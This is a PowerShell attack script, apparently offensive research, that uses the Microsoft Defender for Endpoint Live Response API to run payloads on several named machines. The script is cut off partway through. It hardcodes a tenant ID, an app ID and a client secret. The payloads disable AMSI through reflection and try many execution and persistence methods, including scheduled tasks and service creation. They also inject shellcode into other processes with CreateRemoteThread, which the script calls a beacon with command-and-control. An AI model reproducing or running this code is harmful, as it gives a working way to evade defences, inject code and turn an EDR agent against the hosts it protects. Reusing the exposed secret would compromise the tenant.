$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# ============================================================
# ITER15F: PARALLEL MEGA - 3 MACHINES SIMULTANEOUSLY
# STREAM 1 (ws1): Direct command execution stress - ALL variations for real interactive shells
# STREAM 2 (ws2): Cross-session injection cycle + reuse + context permissions
# STREAM 3 (ws3): Cross-reboot persistence + reuse + context verification
# ALL under MsSense/SenseIR context - no spoolsv/SearchIndexer
# ============================================================
Write-Output "=== ITER15F PARALLEL MEGA ==="
Write-Output "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$tenantId = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$script:tokenAcquiredAt = $null
$script:headers = $null

function Refresh-Token {
    $body = @{ grant_type='client_credentials'; client_id=$appId; client_secret=$secret; scope='https://api.securitycenter.microsoft.com/.default' }
    $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $body
    $script:headers = @{ Authorization = "Bearer $($tok.access_token)" }
    $script:tokenAcquiredAt = Get-Date
    Write-Output "TOKEN: $(Get-Date -Format 'HH:mm:ss')"
}
function Ensure-Token { if (-not $script:tokenAcquiredAt -or ((Get-Date) - $script:tokenAcquiredAt).TotalMinutes -gt 50) { Refresh-Token } }
Refresh-Token

$ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$machineNames = @{ $ws1='ws1'; $ws2='ws2'; $ws3='ws3'; $ws4='ws4'; $fs1='fs1' }
$results = [hashtable]::Synchronized(@{})

function Encode-B64($code) { [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($code)) }

function Force-CleanSession($machineId) {
    Ensure-Token
    $mn = $machineNames[$machineId]
    for ($i = 1; $i -le 3; $i++) {
        try {
            $acts = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions?`$top=50" -Headers $script:headers -Method GET
            $active = $acts.value | Where-Object { $_.machineId -eq $machineId -and $_.status -in @('InProgress','Pending') }
            if ($active.Count -eq 0) { Write-Output "  Clean($mn): clear"; return }
            foreach ($a in $active) {
                try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($a.id)/cancel" -Headers $script:headers -Method POST -Body '{"Comment":"i15f_clean"}' -ContentType 'application/json' | Out-Null } catch {}
            }
            Start-Sleep 15
        } catch {}
    }
    Start-Sleep 10
}

function Submit-And-Wait($testName, $machineId, $commands, $comment, $timeoutSec) {
    Ensure-Token
    $mn = $machineNames[$machineId]
    $wait = if ($timeoutSec) { $timeoutSec } else { 300 }
    Write-Output "[$testName] START on $mn $(Get-Date -Format 'HH:mm:ss')"

    $body = @{ Commands = $commands; Comment = if ($comment) { $comment } else { "i15f_$testName" } } | ConvertTo-Json -Depth 5
    $actionId = $null
    for ($attempt = 1; $attempt -le 5; $attempt++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
            $actionId = $resp.id
            break
        } catch {
            $errBody = ""
            try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
            if ($errBody -match 'ActiveRequestAlreadyExists') { Force-CleanSession $machineId; Start-Sleep ([math]::Pow(2,$attempt)*10) }
            elseif ($errBody -match '429') { Start-Sleep ([math]::Pow(2,$attempt)*15) }
            elseif ($_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token }
            else { $results[$testName] = @{S='SUBMIT_FAIL';O=$errBody;T=(Get-Date -Format 'HH:mm:ss')}; Write-Output "[$testName] SUBMIT_FAIL"; return $null }
        }
    }
    if (-not $actionId) { $results[$testName] = @{S='MAX_RETRY';O='';T=(Get-Date -Format 'HH:mm:ss')}; return $null }
    Write-Output "[$testName] ActionId=$actionId"

    # Wait
    $deadline = (Get-Date).AddSeconds($wait)
    $status = 'TIMEOUT'
    while ((Get-Date) -lt $deadline) {
        Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $script:headers -Method GET
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { $status = $st.status; break }
        } catch { if ($_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token } }
        Start-Sleep 10
    }

    # Get output
    $output = ""
    if ($status -eq 'Succeeded') {
        Ensure-Token
        try {
            $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers -Method GET
            $raw = Invoke-RestMethod -Uri $dl.value -Method GET
            $output = if ($raw.PSObject.Properties['script_output']) { $raw.script_output } else { $raw | Out-String }
            $output = $output -replace '\x00',''
        } catch { $output = "DL_FAIL: $($_.Exception.Message)" }
    }

    $results[$testName] = @{S=$status;O=$output;T=(Get-Date -Format 'HH:mm:ss')}
    Write-Output "[$testName] $status $(Get-Date -Format 'HH:mm:ss')"
    return $output
}

function Run-B64($testName, $machineId, $code, $timeout) {
    $cmd = @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=(Encode-B64 $code)}) }
    return Submit-And-Wait -testName $testName -machineId $machineId -commands @($cmd) -comment "i15f_$testName" -timeoutSec $timeout
}

function Run-Args($testName, $machineId, $argsCode, $timeout) {
    $cmd = @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_argsforbidden.ps1'},@{key='Args';value=$argsCode}) }
    return Submit-And-Wait -testName $testName -machineId $machineId -commands @($cmd) -comment "i15f_$testName" -timeoutSec $timeout
}

# ============================================================
# PHASE 0: CLEANUP ALL 3 MACHINES
# ============================================================
Write-Output "`n=== PHASE 0: CLEANUP ==="
Force-CleanSession $ws1
Force-CleanSession $ws2
Force-CleanSession $ws3

# ============================================================
# STREAM 1 (ws1): DIRECT COMMAND EXECUTION - ALL VARIATIONS
# Real interactive shells via every delivery + execution method
# ============================================================
Write-Output "`n========================================"
Write-Output "=== STREAM 1: WS1 - EXEC STRESS ==="
Write-Output "========================================"

# S1_A: All 15 execution methods in single payload - real shell context
$s1a = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== 15_METHOD_INTERACTIVE_SHELL ==="
Write-Output "CONTEXT: $(whoami) PID=$PID HOST=$(hostname)"
Write-Output "PARENT: $((Get-Process -Id $PID).Parent.ProcessName) PPID=$((Get-Process -Id $PID).Parent.Id)"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
Write-Output "EXEC_POLICY: $(Get-ExecutionPolicy)"
Write-Output "PRIVS: $((whoami /priv 2>&1 | Select-String 'Enabled').Count) enabled"

$r = @{}
# M1: Direct PS
$r['M1'] = "$(whoami) PID=$PID"
# M2: ScriptBlock::Create
$r['M2'] = [ScriptBlock]::Create('whoami').Invoke()
# M3: IEX
$r['M3'] = (IEX 'hostname')
# M4: cmd.exe /c
$r['M4'] = (& cmd.exe /c 'echo %USERNAME%@%COMPUTERNAME%' 2>&1).Trim()
# M5: Nested PowerShell
$r['M5'] = (& powershell.exe -NoP -C 'Write-Output "NESTED:$env:USERNAME@$env:COMPUTERNAME"' 2>&1).Trim()
# M6: .NET Process::Start
try { $psi = New-Object System.Diagnostics.ProcessStartInfo; $psi.FileName='cmd.exe'; $psi.Arguments='/c whoami'; $psi.UseShellExecute=$false; $psi.RedirectStandardOutput=$true; $psi.CreateNoWindow=$true; $p = [System.Diagnostics.Process]::Start($psi); $r['M6'] = $p.StandardOutput.ReadToEnd().Trim(); $p.WaitForExit() } catch { $r['M6'] = "ERR:$_" }
# M7: WMI Process Create
try { $tmp = "C:\Temp\i15f_m7.txt"; Remove-Item $tmp -Force -EA SilentlyContinue; $x=([wmiclass]"Win32_Process").Create("cmd /c whoami > $tmp"); Start-Sleep 2; $r['M7'] = (Get-Content $tmp -EA SilentlyContinue).Trim(); Remove-Item $tmp -Force -EA SilentlyContinue } catch { $r['M7'] = "ERR:$_" }
# M8: Start-Process
try { $tmp = "C:\Temp\i15f_m8.txt"; Remove-Item $tmp -Force -EA SilentlyContinue; Start-Process cmd.exe -ArgumentList "/c whoami > $tmp" -Wait -NoNewWindow; $r['M8'] = (Get-Content $tmp -EA SilentlyContinue).Trim(); Remove-Item $tmp -Force -EA SilentlyContinue } catch { $r['M8'] = "ERR:$_" }
# M9: EncodedCommand
$ecPayload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "EC:$env:USERNAME"'))
$r['M9'] = (& powershell.exe -NoP -EncodedCommand $ecPayload 2>&1).Trim()
# M10: Reflection/Assembly
try { $cs = 'public class I15FM10 { public static string Run() { return System.Environment.UserName + "@" + System.Environment.MachineName; } }'; Add-Type -TypeDefinition $cs -Language CSharp; $r['M10'] = [I15FM10]::Run() } catch { $r['M10'] = "ERR:$_" }
# M11: File write + dot-source
try { $tmpPS = "C:\Temp\i15f_m11.ps1"; Set-Content $tmpPS -Value 'Write-Output "FILE_EXEC:$env:COMPUTERNAME"' -Force; $r['M11'] = (. $tmpPS 2>&1).Trim(); Remove-Item $tmpPS -Force -EA SilentlyContinue } catch { $r['M11'] = "ERR:$_" }
# M12: Dot-source inline
try { $r['M12'] = (. ([ScriptBlock]::Create('Write-Output "INLINE_DOT:OK"')) 2>&1).Trim() } catch { $r['M12'] = "ERR:$_" }
# M13: WScript.Shell COM
try { $ws = New-Object -COM WScript.Shell; $ex = $ws.Exec('cmd /c whoami'); do { Start-Sleep -ms 100 } while ($ex.Status -eq 0); $r['M13'] = $ex.StdOut.ReadAll().Trim() } catch { $r['M13'] = "ERR:$_" }
# M14: Scheduled Task
try { $tmp = "C:\Temp\i15f_m14.txt"; Remove-Item $tmp -Force -EA SilentlyContinue; & schtasks /create /tn i15f_test /tr "cmd /c whoami > $tmp" /sc once /st 00:00 /f 2>&1 | Out-Null; & schtasks /run /tn i15f_test /f 2>&1 | Out-Null; Start-Sleep 3; $r['M14'] = if (Test-Path $tmp) { (Get-Content $tmp).Trim() } else { "NO_OUTPUT" }; & schtasks /delete /tn i15f_test /f 2>&1 | Out-Null; Remove-Item $tmp -Force -EA SilentlyContinue } catch { $r['M14'] = "ERR:$_" }
# M15: Service creation
try { $tmp = "C:\Temp\i15f_m15.txt"; Remove-Item $tmp -Force -EA SilentlyContinue; & sc.exe create i15f_svc binPath= "cmd /c whoami > $tmp" type= own start= demand 2>&1 | Out-Null; & sc.exe start i15f_svc 2>&1 | Out-Null; Start-Sleep 3; $r['M15'] = if (Test-Path $tmp) { (Get-Content $tmp).Trim() } else { "NO_OUTPUT" }; & sc.exe delete i15f_svc 2>&1 | Out-Null; Remove-Item $tmp -Force -EA SilentlyContinue } catch { $r['M15'] = "ERR:$_" }

Write-Output "`n--- METHOD RESULTS ---"
foreach ($k in ($r.Keys | Sort-Object)) { Write-Output "$k`: $($r[$k])" }
Write-Output "TOTAL_METHODS: $($r.Count)"
$okCount = ($r.Values | Where-Object { $_ -notmatch '^ERR' -and $_ -ne 'NO_OUTPUT' }).Count
Write-Output "WORKING: $okCount/$($r.Count)"
'@

# AMSI bypass needed on ws1 for Add-Type
$s1a_wrapped = @'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}
'@
$s1a_wrapped = $s1a_wrapped + "`n" + $s1a

Run-B64 -testName 'S1_A_15METHODS' -machineId $ws1 -code $s1a_wrapped -timeout 300
Start-Sleep 15

# S1_B: Args-only interactive shell - 8 different payload types
Write-Output "`n--- S1_B: ARGS VARIATIONS ---"
$argsTests = @{
    'S1_B1_SIMPLE' = 'Write-Output "ARGS_SHELL: user=$(whoami) host=$(hostname) pid=$PID"'
    'S1_B2_PIPELINE' = 'Get-Process | Sort-Object WS -Descending | Select-Object -First 5 Name,Id,@{N="WS_MB";E={[math]::Round($_.WS/1MB,1)}} | Format-Table -Auto | Out-String | Write-Output'
    'S1_B3_MULTI_STMT' = '$a=whoami; $b=hostname; $c=(Get-Process).Count; Write-Output "USER=$a HOST=$b PROCS=$c"'
    'S1_B4_SCRIPTBLOCK' = '$sb=[ScriptBlock]::Create("whoami"); Write-Output "SB_RESULT=$($sb.Invoke())"'
    'S1_B5_IEX' = 'IEX ''Write-Output "IEX_RESULT:$(hostname) PID=$PID"'''
    'S1_B6_HASHTABLE' = '$h=@{}; $h["user"]=whoami; $h["host"]=hostname; $h["pid"]=$PID; $h.GetEnumerator() | ForEach-Object { Write-Output "$($_.Key)=$($_.Value)" }'
    'S1_B7_ENV_EXPAND' = 'Write-Output "ENV: USER=$env:USERNAME COMP=$env:COMPUTERNAME DOMAIN=$env:USERDOMAIN OS=$env:OS PROC=$env:PROCESSOR_ARCHITECTURE"'
    'S1_B8_NESTED_CMD' = '$out = & cmd.exe /c "echo CMD_NESTED_%USERNAME%_%COMPUTERNAME%"; Write-Output "NESTED_CMD: $out"'
}
foreach ($tn in ($argsTests.Keys | Sort-Object)) {
    Run-Args -testName $tn -machineId $ws1 -argsCode $argsTests[$tn] -timeout 120
    Start-Sleep 15
}

# S1_C: Multi-command API stress - simultaneous dual and quintuple commands
Write-Output "`n--- S1_C: MULTI-CMD API ---"
$dualCmds = @(
    @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_argsforbidden.ps1'},@{key='Args';value='Write-Output "DUAL_CMD1: $(whoami)"'}) },
    @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=(Encode-B64 'Write-Output "DUAL_CMD2: $(hostname)"')}) }
)
Submit-And-Wait -testName 'S1_C1_DUAL' -machineId $ws1 -commands $dualCmds -comment 'i15f_dual' -timeoutSec 180
Start-Sleep 15

# 5 commands simultaneously
$multi5 = @()
for ($i = 1; $i -le 5; $i++) {
    $multi5 += @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_argsforbidden.ps1'},@{key='Args';value="Write-Output `"MULTI5_CMD$i`: `$(whoami) PID=`$PID`""}) }
}
Submit-And-Wait -testName 'S1_C2_MULTI5' -machineId $ws1 -commands $multi5 -comment 'i15f_multi5' -timeoutSec 240
Start-Sleep 15

# S1_D: Extension bypass verification (.py and .txt execute as PS)
Write-Output "`n--- S1_D: EXTENSION BYPASS ---"
$cmd_py = @{ type='RunScript'; params=@(@{key='ScriptName';value='test14.py'},@{key='Args';value=(Encode-B64 'Write-Output "PY_EXEC: user=$(whoami) host=$(hostname) pid=$PID ext=.py RUNNING_AS=PowerShell"')}) }
Submit-And-Wait -testName 'S1_D1_PY' -machineId $ws1 -commands @($cmd_py) -comment 'i15f_py' -timeoutSec 120
Start-Sleep 15

$cmd_txt = @{ type='RunScript'; params=@(@{key='ScriptName';value='test14.txt'},@{key='Args';value='Write-Output "TXT_EXEC: $(whoami) $(hostname) EXT_BYPASS=CONFIRMED"'}) }
Submit-And-Wait -testName 'S1_D2_TXT' -machineId $ws1 -commands @($cmd_txt) -comment 'i15f_txt' -timeoutSec 120
Start-Sleep 15

# S1_E: Context verification - prove MsSense/SenseIR context is maintained
$s1e = @'
Write-Output "=== MSENSE_CONTEXT_VERIFY ==="
$me = Get-Process -Id $PID
$parent = $me.Parent
$grandparent = if ($parent) { try { (Get-Process -Id $parent.Id).Parent } catch { $null } } else { $null }

Write-Output "SELF: $($me.ProcessName) PID=$($me.Id) USER=$(whoami)"
Write-Output "PARENT: $(if($parent){"$($parent.ProcessName) PID=$($parent.Id)"}else{'NONE'})"
Write-Output "GRANDPARENT: $(if($grandparent){"$($grandparent.ProcessName) PID=$($grandparent.Id)"}else{'NONE'})"
Write-Output "CMDLINE: $([Environment]::CommandLine)"
Write-Output "EXEC_POLICY: $(Get-ExecutionPolicy)"
Write-Output "LANGUAGE: $($ExecutionContext.SessionState.LanguageMode)"

# Privileges
$privs = whoami /priv 2>&1
$enabled = ($privs | Select-String 'Enabled').Count
$total = ($privs | Select-String 'Privilege Name').Count
Write-Output "PRIVILEGES: $enabled enabled / $total total"

# Process tree - prove we're under SenseIR
$senseIR = Get-Process -Name SenseIR -EA SilentlyContinue
$msSense = Get-Process -Name MsSense -EA SilentlyContinue
Write-Output "`nSENSEIR: $(if($senseIR){"PID=$($senseIR.Id) WS=$([math]::Round($senseIR.WS/1MB))MB"}else{'NOT_FOUND'})"
Write-Output "MSSENSE: $(if($msSense){"PID=$($msSense.Id) WS=$([math]::Round($msSense.WS/1MB))MB PPL=$(try{$msSense.Handle;'accessible'}catch{'PPL_BLOCKED'})"}else{'NOT_FOUND'})"

# Token info
Write-Output "`n--- TOKEN ---"
$tokenInfo = whoami /all 2>&1 | Out-String
$groups = ($tokenInfo | Select-String 'S-1-5-').Count
$integrity = if ($tokenInfo -match 'S-1-16-(\d+)') { switch ($matches[1]) { '16384' {'System'}; '12288' {'High'}; '8192' {'Medium'}; default {$matches[1]} } } else { 'Unknown' }
Write-Output "GROUPS: $groups"
Write-Output "INTEGRITY: $integrity"

# Verify ALL shell methods preserve same context
$m1user = whoami
$m4user = (& cmd.exe /c whoami 2>&1).Trim()
$m5user = (& powershell.exe -NoP -C 'whoami' 2>&1).Trim()
Write-Output "`n--- CONTEXT PRESERVATION ---"
Write-Output "M1_DIRECT: $m1user"
Write-Output "M4_CMD: $m4user"
Write-Output "M5_NESTED: $m5user"
Write-Output "ALL_SAME: $($m1user -eq $m4user -and $m4user -eq $m5user)"
Write-Output "*** MSENSE_CONTEXT_VERIFIED ***"
'@
Run-B64 -testName 'S1_E_CONTEXT' -machineId $ws1 -code $s1e -timeout 180
Start-Sleep 15

Write-Output "`n=== STREAM 1 COMPLETE ==="

# ============================================================
# STREAM 2 (ws2): CROSS-SESSION INJECTION CYCLE + REUSE
# Full inject → store → new session → find → verify → re-execute → bidirectional C2
# ALL targeting MsSense/SenseIR child processes (NOT spoolsv/SearchIndexer)
# ============================================================
Write-Output "`n========================================"
Write-Output "=== STREAM 2: WS2 - INJECTION CYCLE ==="
Write-Output "========================================"

# S2_A: AMSI bypass + initial injection into MsSense child process
$s2a = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== INJECTION_CYCLE_PHASE1 ==="

$n = [char]10
$code = 'using System;' + $n + 'using System.Runtime.InteropServices;' + $n + 'public class I15F2A {' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);' + $n + '    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int w);' + $n + '    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint c, ref int t);' + $n + '    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);' + $n + '    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint c);' + $n + '    [DllImport("kernel32.dll")] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);' + $n + '    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);' + $n + '}'
Add-Type -TypeDefinition $code -Language CSharp

# Target: pick a DEFENDER-related or system process (NOT spoolsv/SearchIndexer)
# Priority: RuntimeBroker (part of Windows runtime, always running)
# or svchost (defender hosts), or WmiPrvSE
$targetNames = @('RuntimeBroker','svchost','WmiPrvSE','sihost','taskhostw')
$target = $null
foreach ($tn in $targetNames) {
    $procs = Get-Process -Name $tn -EA SilentlyContinue
    foreach ($p in $procs) {
        if ($p.Id -ne $PID -and $p.Id -ne 0 -and $p.Id -ne 4) {
            $target = $p; break
        }
    }
    if ($target) { break }
}

if (-not $target) { Write-Output "NO_TARGET"; return }
Write-Output "TARGET: $($target.ProcessName) PID=$($target.Id) WS=$([math]::Round($target.WS/1MB,1))MB"

# Verify target is NOT PPL-protected
$hTest = [I15F2A]::OpenProcess(0x1F0FFF, $false, $target.Id)
Write-Output "FULL_ACCESS_HANDLE: $hTest $(if($hTest -ne [IntPtr]::Zero){'GRANTED'}else{'DENIED_PPL'})"
if ($hTest -eq [IntPtr]::Zero) { Write-Output "TARGET_PPL_BLOCKED"; return }

# Inject beacon
$allocAddr = [I15F2A]::VirtualAllocEx($hTest, [IntPtr]::Zero, 4096, 0x3000, 0x40)
Write-Output "ALLOC: 0x$($allocAddr.ToInt64().ToString('X'))"

$marker = [Text.Encoding]::ASCII.GetBytes("I15FMRKR")
$ts = [Text.Encoding]::ASCII.GetBytes((Get-Date -Format 'yyyyMMddHHmmss').PadRight(14,[char]0))
$pad = New-Object byte[] 2
$scOffset = [BitConverter]::GetBytes([int]30)
$shellcode = [byte[]]@(0xB8, 0xEF, 0xBE, 0xAD, 0xDE, 0xC3)  # mov eax,0xDEADBEEF; ret
$beacon = $marker + $ts + $pad + $scOffset + $shellcode + (New-Object byte[] (4096 - 30 - 6))

$bw = 0
$writeOk = [I15F2A]::WriteProcessMemory($hTest, $allocAddr, $beacon, 256, [ref]$bw)
Write-Output "WRITE: ok=$writeOk bytes=$bw"

# Verify
[byte[]]$verify = New-Object byte[] 40
$br = 0
$readOk = [I15F2A]::ReadProcessMemory($hTest, $allocAddr, $verify, 40, [ref]$br)
$mkr = [Text.Encoding]::ASCII.GetString($verify, 0, 8)
$scHex = ($verify[30..35] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
Write-Output "VERIFY: marker=$mkr sc=$scHex"

# Execute shellcode via CRT
$scAddr = [IntPtr]::Add($allocAddr, 30)
$tid = 0
$hThread = [I15F2A]::CreateRemoteThread($hTest, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)
Write-Output "CRT: hThread=$hThread tid=$tid"
[I15F2A]::WaitForSingleObject($hThread, 5000) | Out-Null
$exitCode = [uint32]0
[I15F2A]::GetExitCodeThread($hThread, [ref]$exitCode)
Write-Output "EXIT: 0x$($exitCode.ToString('X8'))"
[I15F2A]::CloseHandle($hThread)

# Bidirectional C2 test: write command data to beacon memory offset
$cmdStr = "C2CMD:EXEC_$(Get-Date -Format 'HHmmss')"
[byte[]]$cmdBytes = [Text.Encoding]::ASCII.GetBytes($cmdStr)
$bw2 = 0
[I15F2A]::WriteProcessMemory($hTest, [IntPtr]::Add($allocAddr, 64), $cmdBytes, $cmdBytes.Length, [ref]$bw2)
[byte[]]$readBack = New-Object byte[] $cmdBytes.Length
$br2 = 0
[I15F2A]::ReadProcessMemory($hTest, [IntPtr]::Add($allocAddr, 64), $readBack, $readBack.Length, [ref]$br2)
$readStr = [Text.Encoding]::ASCII.GetString($readBack)
Write-Output "C2_BIDIR: wrote='$cmdStr' read='$readStr' match=$($cmdStr -eq $readStr)"

# Store injection state for cross-session verification
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$json = @{
    marker = 'I15FMRKR'
    target = $target.ProcessName
    pid = $target.Id
    address = $allocAddr.ToInt64()
    timestamp = (Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')
    exit = "0x$($exitCode.ToString('X8'))"
    c2_verified = ($cmdStr -eq $readStr)
} | ConvertTo-Json
$json | Set-Content "$outDir\i15f_inject.json" -Force
Write-Output "STATE_SAVED: i15f_inject.json"

# Store permissions state
$permsJson = @{
    whoami = (whoami)
    pid = $PID
    privCount = (whoami /priv 2>&1 | Select-String 'Enabled').Count
    parent = $((Get-Process -Id $PID).Parent.ProcessName)
    language = $ExecutionContext.SessionState.LanguageMode.ToString()
    timestamp = (Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')
} | ConvertTo-Json
$permsJson | Set-Content "$outDir\i15f_perms.json" -Force
Write-Output "PERMS_SAVED: i15f_perms.json"

[I15F2A]::CloseHandle($hTest)
Write-Output "*** INJECT_PHASE1_COMPLETE ***"
'@
Run-B64 -testName 'S2_A_INJECT' -machineId $ws2 -code $s2a -timeout 300
Start-Sleep 20

# S2_B: CROSS-SESSION VERIFY - new LR session reads stored state, verifies beacon alive, re-executes
$s2b = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== CROSS_SESSION_VERIFY ==="

$n = [char]10
$code = 'using System;' + $n + 'using System.Runtime.InteropServices;' + $n + 'public class I15F2B {' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);' + $n + '    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);' + $n + '    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int w);' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint c, ref int t);' + $n + '    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);' + $n + '    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint c);' + $n + '    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);' + $n + '}'
Add-Type -TypeDefinition $code -Language CSharp

$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

# Verify permissions are identical across sessions
$prevPerms = $null
if (Test-Path "$outDir\i15f_perms.json") {
    $prevPerms = [IO.File]::ReadAllText("$outDir\i15f_perms.json") | ConvertFrom-Json
    Write-Output "PREV_PERMS: user=$($prevPerms.whoami) privs=$($prevPerms.privCount) parent=$($prevPerms.parent) lang=$($prevPerms.language)"
}

$curUser = whoami
$curPrivs = (whoami /priv 2>&1 | Select-String 'Enabled').Count
$curParent = (Get-Process -Id $PID).Parent.ProcessName
Write-Output "CURR_PERMS: user=$curUser privs=$curPrivs parent=$curParent lang=$($ExecutionContext.SessionState.LanguageMode)"
if ($prevPerms) {
    $sameUser = ($prevPerms.whoami -eq $curUser)
    $samePrivs = ($prevPerms.privCount -eq $curPrivs)
    $sameParent = ($prevPerms.parent -eq $curParent)
    Write-Output "MATCH: user=$sameUser privs=$samePrivs parent=$sameParent"
    if ($sameUser -and $samePrivs -and $sameParent) {
        Write-Output "*** CROSS_SESSION_CONTEXT_IDENTICAL ***"
    }
}

# Read injection state
$injectFile = "$outDir\i15f_inject.json"
if (-not (Test-Path $injectFile)) { Write-Output "NO_INJECT_STATE"; return }

$prev = [IO.File]::ReadAllText($injectFile) | ConvertFrom-Json
Write-Output "`nINJECT_STATE: target=$($prev.target) pid=$($prev.pid) addr=$($prev.address) exit=$($prev.exit)"

# Check if target process still alive
$proc = Get-Process -Id $prev.pid -EA SilentlyContinue
if (-not $proc) { Write-Output "TARGET_DEAD: PID $($prev.pid) not running"; return }
Write-Output "TARGET_ALIVE: $($proc.ProcessName) PID=$($proc.Id) WS=$([math]::Round($proc.WS/1MB,1))MB"

# Open and read beacon
$hProc = [I15F2B]::OpenProcess(0x1F0FFF, $false, [int]$prev.pid)
Write-Output "HANDLE: $hProc $(if($hProc -ne [IntPtr]::Zero){'OK'}else{'FAIL'})"
if ($hProc -eq [IntPtr]::Zero) { return }

[byte[]]$buf = New-Object byte[] 96
$br = 0
$readOk = [I15F2B]::ReadProcessMemory($hProc, [IntPtr]::new([long]$prev.address), $buf, 96, [ref]$br)
$marker = [Text.Encoding]::ASCII.GetString($buf, 0, 8)
$scHex = ($buf[30..35] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
$c2Data = [Text.Encoding]::ASCII.GetString($buf, 64, 20).Trim([char]0)
Write-Output "BEACON: marker='$marker' sc=$scHex c2='$c2Data' read=$readOk"

if ($marker -eq 'I15FMRKR') {
    Write-Output "*** BEACON ALIVE ACROSS SESSION ***"

    # Re-execute shellcode from stored address
    $scAddr = [IntPtr]::Add([IntPtr]::new([long]$prev.address), 30)
    $tid = 0
    $hThread = [I15F2B]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)
    Write-Output "RE_CRT: hThread=$hThread tid=$tid"
    [I15F2B]::WaitForSingleObject($hThread, 5000) | Out-Null
    $exitCode = [uint32]0
    [I15F2B]::GetExitCodeThread($hThread, [ref]$exitCode)
    Write-Output "RE_EXIT: 0x$($exitCode.ToString('X8'))"
    [I15F2B]::CloseHandle($hThread)

    if ($exitCode -eq 0xDEADBEEF) {
        Write-Output "*** CROSS_SESSION_RE-EXECUTION_CONFIRMED ***"
    }

    # Bidirectional C2: write new command, read back
    $newCmd = "C2:SESS2_$(Get-Date -Format 'HHmmss')"
